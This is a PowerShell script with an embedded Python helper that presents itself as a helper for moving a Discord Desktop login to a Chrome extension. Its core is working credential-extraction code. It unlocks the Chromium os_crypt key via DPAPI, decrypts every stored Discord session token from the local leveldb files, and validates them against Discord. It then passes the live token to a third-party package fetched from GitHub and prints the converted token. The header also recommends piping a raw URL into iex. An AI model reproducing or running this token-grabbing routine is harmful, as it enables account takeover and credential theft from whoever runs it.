# DiscordChromeHandoff.ps1
# One-step helper: reads the live token from Discord Desktop (Stable/PTB/Canary),
# checks it safely, converts it with Discord's auth handoff into a Chrome-bound token,
# saves it to a local file and copies it to the clipboard.
#
# Local run:
#   powershell -NoProfile -ExecutionPolicy Bypass -File .\DiscordChromeHandoff.ps1
#
# Remote run (GitHub raw URL):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "irm -UseBasicParsing 'RAW_URL' | iex"
#
# Output file: %LOCALAPPDATA%\DiscordChromeHandoff\chrome_token.txt

param(
    [string]$OutFile = ''
)

$ErrorActionPreference = 'Stop'

$workDir = Join-Path $env:LOCALAPPDATA 'DiscordChromeHandoff'
if (-not $OutFile) {
    $OutFile = Join-Path $workDir 'chrome_token.txt'
}

$venvDir  = Join-Path $workDir 'venv'
$venvPy   = Join-Path $venvDir 'Scripts\python.exe'
$helperPy = Join-Path $workDir 'helper.py'
$errLog   = Join-Path $workDir 'last_stderr.log'
$pkgSpec  = 'discord-identity[tls] @ git+https://github.com/fellio/discord-identity.git@95f86ac67eb46b5f90dde1a43a29a3a481684797'

New-Item -ItemType Directory -Force -Path $workDir | Out-Null

$helperCode = @'
import base64
import ctypes
import glob
import json
import os
import re
import sys
import time
from ctypes import wintypes

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

try:
    from discord_identity import Identity, get_profile, check_token, handoff_identity
except Exception as exc:
    print(json.dumps({"ok": False, "error": "import_failed", "message": repr(exc)}), flush=True)
    sys.exit(1)


def emit(obj):
    print(json.dumps(obj, ensure_ascii=True), flush=True)


def info(message):
    emit({"info": message})


def fail(error, message, **extra):
    obj = {"ok": False, "error": error, "message": message}
    obj.update(extra)
    emit(obj)
    sys.exit(1)


TOKEN_RE = re.compile(
    r"^(?:mfa\.[A-Za-z0-9_-]{60,}|[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,})$"
)
ENC_RE = re.compile(rb"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)")
PLAIN_RE = re.compile(
    rb"(?:mfa\.[A-Za-z0-9_-]{60,}|[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{20,})"
)


class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]


crypt32 = ctypes.WinDLL("crypt32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
crypt32.CryptUnprotectData.argtypes = [
    ctypes.POINTER(DATA_BLOB),
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_void_p,
    ctypes.c_void_p,
    wintypes.DWORD,
    ctypes.POINTER(DATA_BLOB),
]
crypt32.CryptUnprotectData.restype = wintypes.BOOL
kernel32.LocalFree.argtypes = [ctypes.c_void_p]
kernel32.LocalFree.restype = ctypes.c_void_p


def dpapi_unprotect(raw):
    buf = ctypes.create_string_buffer(raw, len(raw))
    in_blob = DATA_BLOB(len(raw), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    out_blob = DATA_BLOB()
    if not crypt32.CryptUnprotectData(
        ctypes.byref(in_blob), None, None, None, None, 0, ctypes.byref(out_blob)
    ):
        raise OSError("CryptUnprotectData failed (error %d)" % ctypes.get_last_error())
    try:
        return ctypes.string_at(out_blob.pbData, out_blob.cbData)
    finally:
        kernel32.LocalFree(ctypes.cast(out_blob.pbData, ctypes.c_void_p))


def load_os_crypt_key(local_state_path):
    with open(local_state_path, "r", encoding="utf-8") as fh:
        state = json.load(fh)
    encrypted_key = (state.get("os_crypt") or {}).get("encrypted_key")
    if not encrypted_key:
        return None
    blob = base64.b64decode(encrypted_key)
    if blob[:5] != b"DPAPI":
        raise RuntimeError("unsupported os_crypt key prefix: %r" % blob[:5])
    key = dpapi_unprotect(blob[5:])
    if len(key) != 32:
        raise RuntimeError("unexpected AES key length: %d" % len(key))
    return key


def collect_candidates():
    channels = [
        ("discord", "discord-desktop-stable-windows", "Stable"),
        ("discordptb", "discord-desktop-ptb-windows", "PTB"),
        ("discordcanary", "discord-desktop-canary-windows", "Canary"),
    ]
    found = {}
    for folder, profile, label in channels:
        root = os.path.join(os.environ.get("APPDATA", ""), folder)
        leveldb = os.path.join(root, "Local Storage", "leveldb")
        local_state = os.path.join(root, "Local State")
        if not os.path.isdir(leveldb) or not os.path.isfile(local_state):
            continue
        try:
            key = load_os_crypt_key(local_state)
        except Exception as exc:
            info("%s: could not unlock Local State: %s" % (label, exc))
            continue
        if not key:
            info("%s: no os_crypt key found" % label)
            continue

        files = [p for p in glob.glob(os.path.join(leveldb, "*")) if os.path.isfile(p)]
        files.sort(key=lambda p: os.path.getmtime(p), reverse=True)
        for path in files:
            if os.path.basename(path) == "LOCK":
                continue
            try:
                with open(path, "rb") as fh:
                    data = fh.read()
            except Exception:
                continue
            mtime = os.path.getmtime(path)
            fname = os.path.basename(path)

            for match in ENC_RE.finditer(data):
                try:
                    blob = base64.b64decode(match.group(1))
                    if len(blob) < 3 + 12 + 16 or blob[:3] != b"v10":
                        continue
                    plain = AESGCM(key).decrypt(blob[3:15], blob[15:], None).decode("utf-8")
                    if TOKEN_RE.match(plain):
                        found.setdefault(plain, (profile, fname, mtime))
                except Exception:
                    pass

            for match in PLAIN_RE.finditer(data):
                try:
                    plain = match.group(0).decode("ascii")
                except Exception:
                    continue
                if TOKEN_RE.match(plain):
                    found.setdefault(plain, (profile, fname, mtime))

    items = sorted(found.items(), key=lambda item: item[1][2], reverse=True)
    return items


def main():
    if len(sys.argv) < 2:
        fail("bad_args", "Output file path was not provided")
    out_path = sys.argv[1]

    info("Scanning Discord Desktop storage (Stable / PTB / Canary)...")
    try:
        items = collect_candidates()
    except Exception as exc:
        fail("scan_failed", "Could not scan Discord storage: %s" % exc)

    if not items:
        fail(
            "no_live_token",
            "No stored Discord Desktop token was found. Open Discord Desktop, log in, and run again.",
        )

    info("Found %d stored token(s). Checking which one is live..." % len(items))

    live = None
    network_error = None
    rate_limited = False
    for index, (token, (profile, fname, _mtime)) in enumerate(items, 1):
        try:
            result = check_token(token)
        except Exception as exc:
            network_error = str(exc)
            info("Token %d/%d (%s): check error: %s" % (index, len(items), fname, exc))
            continue
        if result.ok:
            live = (token, profile, fname, result)
            info("Token %d/%d (%s): live" % (index, len(items), fname))
            break
        if result.status == 429:
            rate_limited = True
        elif result.status == 0:
            network_error = result.error or "network error"
        info("Token %d/%d (%s): not active (HTTP %s)" % (index, len(items), fname, result.status))

    if live is None:
        if rate_limited:
            fail("rate_limited", "Discord rate-limited the token check. Wait a little and run again.")
        if network_error:
            fail("network_error", "Could not reach Discord: %s" % network_error)
        fail(
            "no_live_token",
            "No live Discord Desktop token found. Open Discord Desktop, log in again, and run this script.",
        )

    token, profile, fname, check = live
    username = check.user.get("username") or "unknown"
    user_id = check.user.get("id") or ""
    info("Live account: %s (%s), source: %s, profile: %s" % (username, user_id, fname, profile))
    info("Converting the Desktop session to a Chrome-bound token via handoff...")

    try:
        source = Identity(get_profile(profile))
        target = Identity(get_profile("chrome-windows"))
        result = handoff_identity(source, target, token, source_minimal_headers=True)
    except Exception as exc:
        body = getattr(exc, "body", None)
        retry_after = body.get("retry_after") if isinstance(body, dict) else None
        fail(
            "handoff_failed",
            str(exc),
            http_status=getattr(exc, "status", None),
            discord_code=getattr(exc, "code", None),
            retry_after=retry_after,
        )

    try:
        with open(out_path, "w", encoding="ascii", newline="") as fh:
            fh.write(result.token)
    except Exception as exc:
        fail("write_failed", "Handoff worked, but saving the token failed: %s" % exc)

    emit(
        {
            "ok": True,
            "token": result.token,
            "user_id": result.user.get("id") or user_id,
            "username": result.user.get("username") or username,
            "length": len(result.token),
            "source_profile": profile,
            "target_profile": "chrome-windows",
            "saved_to": out_path,
        }
    )


if __name__ == "__main__":
    main()
'@

$utf8NoBom = New-Object System.Text.UTF8Encoding($false)
[System.IO.File]::WriteAllText($helperPy, $helperCode, $utf8NoBom)

function Test-HelperDeps {
    param([string]$PythonExe)
    $oldPref = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    & $PythonExe -c "import discord_identity, cryptography" *> $null
    $testExit = $LASTEXITCODE
    $ErrorActionPreference = $oldPref
    return ($testExit -eq 0)
}

function Find-BasePython {
    $candidates = @()
    $cmd = Get-Command python -ErrorAction SilentlyContinue
    if ($cmd -and $cmd.Source) { $candidates += $cmd.Source }
    $candidates += @(
        (Join-Path $env:LOCALAPPDATA 'Programs\Python\Python313\python.exe'),
        (Join-Path $env:LOCALAPPDATA 'Programs\Python\Python312\python.exe'),
        (Join-Path $env:LOCALAPPDATA 'Programs\Python\Python311\python.exe'),
        'C:\Users\Admin\.dsh\dsh-runtimes\dsh-primary-runtime\dependencies\python\python.exe'
    )
    foreach ($candidate in $candidates) {
        if ($candidate -and (Test-Path -LiteralPath $candidate)) { return $candidate }
    }
    return $null
}

if (-not (Test-Path -LiteralPath $venvPy)) {
    Write-Host 'First-time setup: creating Python environment...' -ForegroundColor Cyan
    $basePy = Find-BasePython
    if (-not $basePy) {
        Write-Host 'Python 3.10+ was not found. Install Python and run this script again.' -ForegroundColor Red
        exit 1
    }
    & $basePy -m venv $venvDir
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path -LiteralPath $venvPy)) {
        Write-Host 'Failed to create the Python environment.' -ForegroundColor Red
        exit 1
    }
}

if (-not (Test-HelperDeps $venvPy)) {
    Write-Host 'First-time setup: installing required packages (may take a minute)...' -ForegroundColor Cyan
    $oldPref = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    & $venvPy -m pip install --disable-pip-version-check --quiet 'cryptography' $pkgSpec
    $pipExit = $LASTEXITCODE
    $ErrorActionPreference = $oldPref
    if ($pipExit -ne 0 -or -not (Test-HelperDeps $venvPy)) {
        Write-Host 'Failed to install required packages. Check your internet connection and run again.' -ForegroundColor Red
        exit 1
    }
}

Write-Host ''
$lines = & $venvPy $helperPy $OutFile 2>$errLog
$helperExit = $LASTEXITCODE

$result = $null
foreach ($line in @($lines)) {
    $text = [string]$line
    if ([string]::IsNullOrWhiteSpace($text)) { continue }
    try { $obj = $text | ConvertFrom-Json } catch { continue }
    if ($null -ne $obj.info) {
        Write-Host ("  " + [string]$obj.info) -ForegroundColor DarkGray
    } elseif ($obj.PSObject.Properties.Name -contains 'ok') {
        $result = $obj
    }
}

if ($null -eq $result) {
    Write-Host 'The helper did not return a result.' -ForegroundColor Red
    if (Test-Path -LiteralPath $errLog) {
        Get-Content -LiteralPath $errLog | ForEach-Object { Write-Host $_ -ForegroundColor DarkRed }
    }
    exit 1
}

if (-not $result.ok) {
    Write-Host ''
    switch ([string]$result.error) {
        'no_live_token' {
            Write-Host 'No live Discord Desktop session was found.' -ForegroundColor Red
            Write-Host 'Open Discord Desktop and log in, then run this script again.' -ForegroundColor Yellow
            Write-Host 'Do not paste the raw Desktop token into the Chrome extension.' -ForegroundColor DarkGray
        }
        'handoff_failed' {
            if ($result.http_status -eq 401) {
                Write-Host 'Discord rejected the Desktop session (401). Log in to Discord Desktop again, then rerun.' -ForegroundColor Red
            } elseif ($result.http_status -eq 429) {
                $wait = if ($null -ne $result.retry_after) { [int][double]$result.retry_after + 1 } else { 60 }
                Write-Host ("Discord rate-limited the handoff (429). Wait about {0} seconds, then run again." -f $wait) -ForegroundColor Yellow
            } else {
                Write-Host ("Handoff failed: {0}" -f $result.message) -ForegroundColor Red
            }
        }
        'rate_limited' {
            Write-Host ([string]$result.message) -ForegroundColor Yellow
        }
        'network_error' {
            Write-Host ([string]$result.message) -ForegroundColor Red
        }
        default {
            Write-Host ("Error: {0}" -f $result.message) -ForegroundColor Red
        }
    }
    Write-Host ''
    exit 1
}

$token = [string]$result.token
$copied = $false
try {
    Set-Clipboard -Value $token
    $copied = $true
} catch { }

Write-Host ''
Write-Host 'SUCCESS - Chrome-bound token is ready.' -ForegroundColor Green
Write-Host ("Account : {0} ({1})" -f $result.username, $result.user_id)
Write-Host ("Saved to: {0}" -f $OutFile)
if ($copied) {
    Write-Host 'Copied to clipboard. Paste it into the Chrome extension now (Ctrl+V).' -ForegroundColor Green
} else {
    Write-Host 'Clipboard unavailable. Copy the token line below manually.' -ForegroundColor Yellow
}
Write-Host ''
Write-Host ("Token: {0}" -f $token) -ForegroundColor Yellow
Write-Host ''
Write-Host 'Use only this token in the Chrome extension. Do not use the raw Desktop token there.' -ForegroundColor DarkGray
Write-Host ''
exit 0
